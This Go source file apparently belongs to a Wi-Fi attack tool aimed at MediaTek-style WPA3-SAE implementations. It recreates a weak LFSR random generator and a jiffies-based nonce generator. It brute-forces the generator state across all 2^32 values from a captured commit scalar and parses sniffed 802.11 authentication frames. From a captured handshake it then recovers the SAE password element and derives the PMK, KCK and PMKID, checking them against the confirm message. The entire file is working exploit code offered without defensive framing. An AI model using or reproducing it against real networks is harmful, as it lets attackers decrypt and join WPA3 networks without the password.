package wpa

import (
	"bytes"
	"crypto/hmac"
	"crypto/sha1"
	"crypto/sha256"
	"encoding/binary"
	"errors"
	"fmt"
	"math/big"
	"math/bits"
	"runtime"
	"sync"
	"sync/atomic"
	"time"
)

const (
	mtkTap             = uint32(0x4000002b)
	mtkGenBaseLen      = 91
	mtkGenRounds       = 32
	mtkInitialJiffies  = uint64(0xfffedb08)
	mtkDefaultHZ       = 250
	mtkDefaultBootBSS  = 16.824
	mtkDefaultClockWin = 60 * mtkDefaultHZ
)

var (
	mtkOrderLimbs = [4]uint64{
		0xf3b9cac2fc632551,
		0xbce6faada7179e84,
		0xffffffffffffffff,
		0xffffffff00000000,
	}
	mtkRowOnce sync.Once
	mtkRows    [32][8]uint64
)

func MTKInitialJiffies() uint64 { return mtkInitialJiffies }
func MTKHZ() int                { return mtkDefaultHZ }
func MTKBootToBSS() float64     { return mtkDefaultBootBSS }
func MTKClockWindow() int       { return mtkDefaultClockWin }

func MTKRandomByte(state uint32) (byte, uint32) {
	var out byte
	for bit := 0; bit < 8; bit++ {
		lsb := state & 1
		state >>= 1
		if lsb != 0 {
			state = (state ^ mtkTap) | 0x80000000
		}
		out = (out << 1) | byte(lsb)
	}
	return out, state
}

func MTKStreamFrom(state uint32, n int) ([]byte, []uint32) {
	out := make([]byte, n)
	states := make([]uint32, 0, n)
	for i := 0; i < n; i++ {
		b, next := MTKRandomByte(state)
		out[i] = b
		states = append(states, next)
		state = next
	}
	return out, states
}

type MTKCandidate struct {
	Tick  uint64
	Slip  int
	Nonce [32]byte
}

func mtkTickValue(tick uint64, bits int) uint64 {
	if bits == 32 {
		return tick & 0xffffffff
	}
	return tick
}

func mtkGenBase(mac []byte, tick uint64, jiffiesBits int) [mtkGenBaseLen]byte {
	var base [mtkGenBaseLen]byte
	for i := 0; i < 64; i++ {
		base[i] = 0x36
	}
	off := 64
	copy(base[off:], []byte("Init Counter"))
	off += len("Init Counter")
	base[off] = 0
	off++
	copy(base[off:], mac)
	off += 6
	binary.LittleEndian.PutUint64(base[off:], mtkTickValue(tick, jiffiesBits))
	return base
}

func mtkHmacRound(base *[mtkGenBaseLen]byte, prev [32]byte, round int, counter byte) [20]byte {
	var buf [128]byte
	copy(buf[:mtkGenBaseLen], base[:])
	off := mtkGenBaseLen
	copy(buf[off:off+32], prev[:])
	off += 32
	buf[off] = byte(round)
	buf[off+1] = byte(round >> 8)
	off += 2
	buf[off] = counter
	off++

	inner := sha1.Sum(buf[:off])
	var outer [84]byte
	for i := 0; i < 64; i++ {
		outer[i] = 0x5c
	}
	copy(outer[64:], inner[:])
	return sha1.Sum(outer[:])
}

func mtkGenRound(base *[mtkGenBaseLen]byte, prev [32]byte, round int) [32]byte {
	first := mtkHmacRound(base, prev, round, 0)
	second := mtkHmacRound(base, prev, round, 1)
	var out [32]byte
	copy(out[:20], first[:])
	copy(out[20:], second[:12])
	return out
}

func mtkGenPrefixes(mac []byte, tick uint64, jiffiesBits int) ([33][32]byte, [mtkGenBaseLen]byte, [mtkGenBaseLen]byte) {
	base1 := mtkGenBase(mac, tick, jiffiesBits)
	base2 := mtkGenBase(mac, mtkTickValue(tick+1, jiffiesBits), jiffiesBits)
	var prefix [33][32]byte
	for r := 0; r < mtkGenRounds; r++ {
		prefix[r+1] = mtkGenRound(&base1, prefix[r], r)
	}
	return prefix, base1, base2
}

func MTKGenRandom(mac []byte, tick uint64, slip int, jiffiesBits int) [32]byte {
	base1 := mtkGenBase(mac, tick, jiffiesBits)
	var base2 [mtkGenBaseLen]byte
	if slip >= 0 {
		base2 = mtkGenBase(mac, mtkTickValue(tick+1, jiffiesBits), jiffiesBits)
	}
	var prev [32]byte
	for r := 0; r < mtkGenRounds; r++ {
		base := &base1
		if slip >= 0 && r >= slip {
			base = &base2
		}
		prev = mtkGenRound(base, prev, r)
	}
	return prev
}

func mtkGenSlips(mac []byte, tick uint64, jiffiesBits int) [mtkGenRounds][32]byte {
	prefix, _, base2 := mtkGenPrefixes(mac, tick, jiffiesBits)
	var out [mtkGenRounds][32]byte
	for slip := 0; slip < mtkGenRounds; slip++ {
		res := prefix[slip]
		for r := slip; r < mtkGenRounds; r++ {
			res = mtkGenRound(&base2, res, r)
		}
		out[slip] = res
	}
	return out
}

func mtkOffsets(window int) []int {
	out := make([]int, 0, 2*window+1)
	out = append(out, 0)
	for n := 1; n <= window; n++ {
		out = append(out, -n, n)
	}
	return out
}

func mtkAddOffset(center uint64, offset int, jiffiesBits int) (uint64, bool) {
	if jiffiesBits == 64 {
		if offset >= 0 {
			return center + uint64(offset), true
		}
		delta := uint64(-offset)
		if center < delta {
			return 0, false
		}
		return center - delta, true
	}
	v := center + uint64(int64(offset))
	return v & 0xffffffff, true
}

func MTKNonceCandidates(mac []byte, center uint64, window int, includeSlips bool, limit int, jiffiesBits int, slipTick *uint64) []MTKCandidate {
	if limit < 1 {
		return nil
	}
	seen := make(map[[32]byte]bool, limit)
	out := make([]MTKCandidate, 0, limit)
	ticks := make([]uint64, 0, 2*window+1)
	for _, offset := range mtkOffsets(window) {
		tick, ok := mtkAddOffset(center, offset, jiffiesBits)
		if !ok {
			continue
		}
		ticks = append(ticks, tick)
		nonce := MTKGenRandom(mac, tick, -1, jiffiesBits)
		if seen[nonce] {
			continue
		}
		seen[nonce] = true
		out = append(out, MTKCandidate{Tick: tick, Slip: -1, Nonce: nonce})
		if len(out) >= limit {
			return out
		}
	}
	if !includeSlips {
		return out
	}
	slipTicks := ticks
	if slipTick != nil {
		found := false
		for _, tick := range ticks {
			if tick == *slipTick {
				found = true
				break
			}
		}
		if found {
			slipTicks = make([]uint64, 0, len(ticks))
			slipTicks = append(slipTicks, *slipTick)
			for _, tick := range ticks {
				if tick != *slipTick {
					slipTicks = append(slipTicks, tick)
				}
			}
		}
	}
	for _, tick := range slipTicks {
		slips := mtkGenSlips(mac, tick, jiffiesBits)
		for slip := 0; slip < mtkGenRounds; slip++ {
			nonce := slips[slip]
			if seen[nonce] {
				continue
			}
			seen[nonce] = true
			out = append(out, MTKCandidate{Tick: tick, Slip: slip, Nonce: nonce})
			if len(out) >= limit {
				return out
			}
		}
	}
	return out
}

func MTKFindClock(mac []byte, nonce [32]byte, center uint64, window int, includeSlips bool, jiffiesBits int, threads int) (uint64, int, bool) {
	if threads < 1 {
		threads = runtime.NumCPU()
	}
	ticks := make([]uint64, 0, 2*window+1)
	for _, offset := range mtkOffsets(window) {
		tick, ok := mtkAddOffset(center, offset, jiffiesBits)
		if !ok {
			continue
		}
		ticks = append(ticks, tick)
	}
	search := func(slips bool) (uint64, int, bool) {
		var stop atomic.Bool
		var once sync.Once
		var foundTick uint64
		var foundSlip int
		var found bool
		var next atomic.Int64
		var wg sync.WaitGroup
		workers := threads
		if workers > len(ticks) {
			workers = len(ticks)
		}
		if workers < 1 {
			workers = 1
		}
		for w := 0; w < workers; w++ {
			wg.Add(1)
			go func() {
				defer wg.Done()
				for {
					if stop.Load() {
						return
					}
					idx := int(next.Add(1) - 1)
					if idx >= len(ticks) {
						return
					}
					tick := ticks[idx]
					if !slips {
						if MTKGenRandom(mac, tick, -1, jiffiesBits) == nonce {
							once.Do(func() {
								foundTick, foundSlip, found = tick, -1, true
								stop.Store(true)
							})
							return
						}
						continue
					}
					candidates := mtkGenSlips(mac, tick, jiffiesBits)
					for slip := 0; slip < mtkGenRounds; slip++ {
						if candidates[slip] == nonce {
							once.Do(func() {
								if slip == 0 {
									foundTick = mtkTickValue(tick+1, jiffiesBits)
									foundSlip = -1
								} else {
									foundTick = tick
									foundSlip = slip
								}
								found = true
								stop.Store(true)
							})
							return
						}
					}
				}
			}()
		}
		wg.Wait()
		return foundTick, foundSlip, found
	}
	if tick, slip, ok := search(false); ok {
		return tick, slip, true
	}
	if includeSlips {
		return search(true)
	}
	return 0, -1, false
}

func mtkInitRows() {
	mtkRowOnce.Do(func() {
		for bit := 0; bit < 32; bit++ {
			var stream [64]byte
			state := uint32(1) << uint(bit)
			for i := 0; i < 64; i++ {
				b, next := MTKRandomByte(state)
				stream[i] = b
				state = next
			}
			for w := 0; w < 8; w++ {
				mtkRows[bit][w] = binary.BigEndian.Uint64(stream[w*8 : w*8+8])
			}
		}
	})
}

func mtkRowXor(o *[8]uint64, bit int) {
	for w := 0; w < 8; w++ {
		o[w] ^= mtkRows[bit][w]
	}
}

func mtkCandidateIs(o *[8]uint64, target [4]uint64) bool {
	l0, c := bits.Add64(o[3], o[7], 0)
	l1, c := bits.Add64(o[2], o[6], c)
	l2, c := bits.Add64(o[1], o[5], c)
	l3, c := bits.Add64(o[0], o[4], c)
	ge := c != 0
	if !ge {
		if l3 != mtkOrderLimbs[3] {
			ge = l3 > mtkOrderLimbs[3]
		} else if l2 != mtkOrderLimbs[2] {
			ge = l2 > mtkOrderLimbs[2]
		} else if l1 != mtkOrderLimbs[1] {
			ge = l1 > mtkOrderLimbs[1]
		} else {
			ge = l0 >= mtkOrderLimbs[0]
		}
	}
	if ge {
		var b uint64
		l0, b = bits.Sub64(l0, mtkOrderLimbs[0], 0)
		l1, b = bits.Sub64(l1, mtkOrderLimbs[1], b)
		l2, b = bits.Sub64(l2, mtkOrderLimbs[2], b)
		l3, _ = bits.Sub64(l3, mtkOrderLimbs[3], b)
	}
	return l0 == target[0] && l1 == target[1] && l2 == target[2] && l3 == target[3]
}

func MTKSearchState(scalar *big.Int, threads int, limit uint64, all bool, progress func(uint64)) []uint32 {
	if threads < 1 {
		threads = runtime.NumCPU()
	}
	if limit == 0 || limit > (uint64(1)<<32) {
		limit = uint64(1) << 32
	}
	if limit < 1 {
		return nil
	}
	mtkInitRows()

	var scalarBytes [32]byte
	scalar.FillBytes(scalarBytes[:])
	var target [4]uint64
	for limb := 0; limb < 4; limb++ {
		start := 24 - 8*limb
		target[limb] = binary.BigEndian.Uint64(scalarBytes[start : start+8])
	}

	total := limit - 1
	span := (total + uint64(threads) - 1) / uint64(threads)
	type job struct{ start, end uint64 }
	jobs := make([]job, 0, threads)
	for t := 0; t < threads; t++ {
		start := uint64(1) + uint64(t)*span
		if start >= limit {
			break
		}
		end := start + span
		if end > limit {
			end = limit
		}
		jobs = append(jobs, job{start: start, end: end})
	}

	var mu sync.Mutex
	matches := make([]uint32, 0, 1)
	var stop atomic.Bool
	var tested atomic.Uint64
	var wg sync.WaitGroup

	for _, j := range jobs {
		wg.Add(1)
		go func(j job) {
			defer wg.Done()
			g := uint32(j.start ^ (j.start >> 1))
			var o [8]uint64
			for bit := 0; bit < 32; bit++ {
				if (g>>uint(bit))&1 != 0 {
					mtkRowXor(&o, bit)
				}
			}
			i := j.start
			var done uint64
			for i < j.end {
				if i&0xfffff == 0 && stop.Load() {
					break
				}
				if mtkCandidateIs(&o, target) {
					mu.Lock()
					matches = append(matches, g)
					mu.Unlock()
					if !all {
						stop.Store(true)
						break
					}
				}
				i++
				done++
				if i < j.end {
					bit := bits.TrailingZeros64(i)
					g ^= uint32(1) << uint(bit)
					mtkRowXor(&o, bit)
				}
			}
			tested.Add(done)
		}(j)
	}

	doneCh := make(chan struct{})
	go func() {
		wg.Wait()
		close(doneCh)
	}()
	if progress != nil {
		ticker := time.NewTicker(200 * time.Millisecond)
		defer ticker.Stop()
		for {
			select {
			case <-doneCh:
				progress(tested.Load())
				return matches
			case <-ticker.C:
				progress(tested.Load())
			}
		}
	}
	<-doneCh
	return matches
}

type MTKSAECommit struct {
	Body   []byte
	Status uint16
	Packet int
	FromAP bool
	STA    []byte
}

type MTKSAEConfirm struct {
	Body   []byte
	FromAP bool
}

type MTKSAECapture struct {
	APCommits   []MTKSAECommit
	STACommits  []MTKSAECommit
	APConfirms  []MTKSAEConfirm
	STAConfirms []MTKSAEConfirm
	Packets     int
}

func radiotapHasFCS(p []byte) bool {
	if len(p) < 8 {
		return false
	}
	present := binary.LittleEndian.Uint32(p[4:8])
	if present&2 == 0 {
		return false
	}
	off := 8
	word := present
	for word&0x80000000 != 0 {
		if off+4 > len(p) {
			return false
		}
		word = binary.LittleEndian.Uint32(p[off : off+4])
		off += 4
	}
	if present&1 != 0 {
		off = ((off + 7) &^ 7) + 8
	}
	if off >= len(p) {
		return false
	}
	return p[off]&0x10 != 0
}

func MTKStripRadiotap(frame []byte) ([]byte, error) {
	if len(frame) < 8 {
		return nil, errors.New("truncated radiotap header")
	}
	hlen := int(binary.LittleEndian.Uint16(frame[2:4]))
	if hlen < 8 || hlen > len(frame) {
		return nil, fmt.Errorf("invalid radiotap length %d", hlen)
	}
	fcs := radiotapHasFCS(frame)
	out := frame[hlen:]
	if fcs && len(out) >= 28 {
		out = out[:len(out)-4]
	}
	return out, nil
}

func (c *MTKSAECapture) AddFrame(frame []byte, bssid []byte, packet int) {
	c.Packets++
	if len(frame) < 30 || frame[0] != 0xb0 || frame[1]&0x40 != 0 {
		return
	}
	alg := binary.LittleEndian.Uint16(frame[24:26])
	if alg != 3 {
		return
	}
	seq := binary.LittleEndian.Uint16(frame[26:28])
	status := binary.LittleEndian.Uint16(frame[28:30])
	addr1 := frame[4:10]
	addr2 := frame[10:16]
	addr3 := frame[16:22]
	fromAP := bssid != nil && bytes.Equal(addr2, bssid)
	body := append([]byte(nil), frame[30:]...)
	if seq == 1 {
		if fromAP {
			if !bytes.Equal(addr2, addr3) || (status != 0 && status != 126) {
				return
			}
			c.APCommits = append(c.APCommits, MTKSAECommit{Body: body, Status: status, Packet: packet, FromAP: true, STA: append([]byte(nil), addr1...)})
		} else {
			c.STACommits = append(c.STACommits, MTKSAECommit{Body: body, Status: status, Packet: packet, STA: append([]byte(nil), addr2...)})
		}
	} else if seq == 2 {
		if fromAP {
			c.APConfirms = append(c.APConfirms, MTKSAEConfirm{Body: body, FromAP: true})
		} else {
			c.STAConfirms = append(c.STAConfirms, MTKSAEConfirm{Body: body})
		}
	}
}

func (c *MTKSAECapture) UniqueAPCommits() []MTKSAECommit {
	seen := make(map[string]bool)
	out := make([]MTKSAECommit, 0, len(c.APCommits))
	for _, f := range c.APCommits {
		n := len(f.Body)
		if n > 98 {
			n = 98
		}
		key := string(f.Body[:n])
		if seen[key] {
			continue
		}
		seen[key] = true
		out = append(out, f)
	}
	return out
}

type MTKSAEResult struct {
	PMK            []byte
	KCK            []byte
	Rand           *big.Int
	Mask           *big.Int
	PMKID          []byte
	ScalarMatch    bool
	ConfirmChecked bool
	ConfirmMatch   bool
	ConfirmSource  string
}

func mtkParseCommitBody(body []byte) (scalar, elemX, elemY *big.Int, err error) {
	if len(body) < 98 {
		return nil, nil, nil, fmt.Errorf("commit body too short (%d bytes)", len(body))
	}
	group := binary.LittleEndian.Uint16(body[0:2])
	if group != saeGroup {
		return nil, nil, nil, fmt.Errorf("commit is for group %d, only group 19 is supported", group)
	}
	scalar = new(big.Int).SetBytes(body[2:34])
	elemX = new(big.Int).SetBytes(body[34:66])
	elemY = new(big.Int).SetBytes(body[66:98])
	return scalar, elemX, elemY, nil
}

func MTKDerivePMKFromCapture(state uint32, cap *MTKSAECapture) (*MTKSAEResult, error) {
	if cap == nil || len(cap.APCommits) == 0 {
		return nil, errors.New("capture has no AP SAE commit")
	}
	if len(cap.STACommits) == 0 {
		return nil, errors.New("capture has no station SAE commit")
	}
	apc := cap.APCommits[len(cap.APCommits)-1]
	stc := cap.STACommits[len(cap.STACommits)-1]
	scAP, elAPX, elAPY, err := mtkParseCommitBody(apc.Body)
	if err != nil {
		return nil, err
	}
	scST, elSTX, elSTY, err := mtkParseCommitBody(stc.Body)
	if err != nil {
		return nil, err
	}
	if !p256Curve.IsOnCurve(elAPX, elAPY) || !p256Curve.IsOnCurve(elSTX, elSTY) {
		return nil, errors.New("commit element is not on P-256")
	}

	stream, _ := MTKStreamFrom(state, 64)
	randInt := new(big.Int).SetBytes(stream[:32])
	maskInt := new(big.Int).SetBytes(stream[32:64])
	res := &MTKSAEResult{Rand: randInt, Mask: maskInt}

	sum := new(big.Int).Add(randInt, maskInt)
	sum.Mod(sum, p256N)
	res.ScalarMatch = sum.Cmp(scAP) == 0

	maskInv := new(big.Int).ModInverse(maskInt, p256N)
	if maskInv == nil {
		return nil, errors.New("generator mask is not invertible")
	}
	pweX, pweY := p256Curve.ScalarMult(elAPX, elAPY, maskInv.Bytes())
	if pweX == nil {
		return nil, errors.New("could not recover password element")
	}
	pweY = new(big.Int).Sub(p256P, pweY)
	pweY.Mod(pweY, p256P)
	if !p256Curve.IsOnCurve(pweX, pweY) {
		return nil, errors.New("recovered password element is not on P-256")
	}

	sx, sy := p256Curve.ScalarMult(pweX, pweY, pad32(scST))
	if sx == nil {
		return nil, errors.New("SAE scalar multiplication failed")
	}
	kx, ky := p256Curve.Add(sx, sy, elSTX, elSTY)
	if kx == nil {
		return nil, errors.New("SAE point addition failed")
	}
	sharedX, _ := p256Curve.ScalarMult(kx, ky, pad32(randInt))
	if sharedX == nil {
		return nil, errors.New("SAE shared secret is the point at infinity")
	}
	k := pad32(sharedX)

	zero := make([]byte, sha256.Size)
	mac := hmac.New(sha256.New, zero)
	mac.Write(k)
	keyseed := mac.Sum(nil)

	ctxInt := new(big.Int).Add(scAP, scST)
	ctxInt.Mod(ctxInt, p256N)
	ctx := pad32(ctxInt)
	keys := sha256PRF(keyseed, "SAE KCK and PMK", ctx, 512)
	res.KCK = keys[:sha256.Size]
	res.PMK = keys[sha256.Size:]
	res.PMKID = append([]byte(nil), ctx[:16]...)

	var conf *MTKSAEConfirm
	order := make([]byte, 0, 96)
	if len(cap.STAConfirms) > 0 {
		conf = &cap.STAConfirms[len(cap.STAConfirms)-1]
		order = append(order, stc.Body[2:98]...)
		order = append(order, apc.Body[2:98]...)
		res.ConfirmSource = "station"
	} else if len(cap.APConfirms) > 0 {
		conf = &cap.APConfirms[len(cap.APConfirms)-1]
		order = append(order, apc.Body[2:98]...)
		order = append(order, stc.Body[2:98]...)
		res.ConfirmSource = "access point"
	}
	if conf != nil && len(conf.Body) >= 2+sha256.Size {
		res.ConfirmChecked = true
		cmac := hmac.New(sha256.New, res.KCK)
		cmac.Write(conf.Body[:2])
		cmac.Write(order)
		mine := cmac.Sum(nil)
		res.ConfirmMatch = hmac.Equal(mine, conf.Body[2:2+sha256.Size])
	}
	return res, nil
}

func MTKCommitScalar(body []byte) (*big.Int, error) {
	scalar, _, _, err := mtkParseCommitBody(body)
	return scalar, err
}
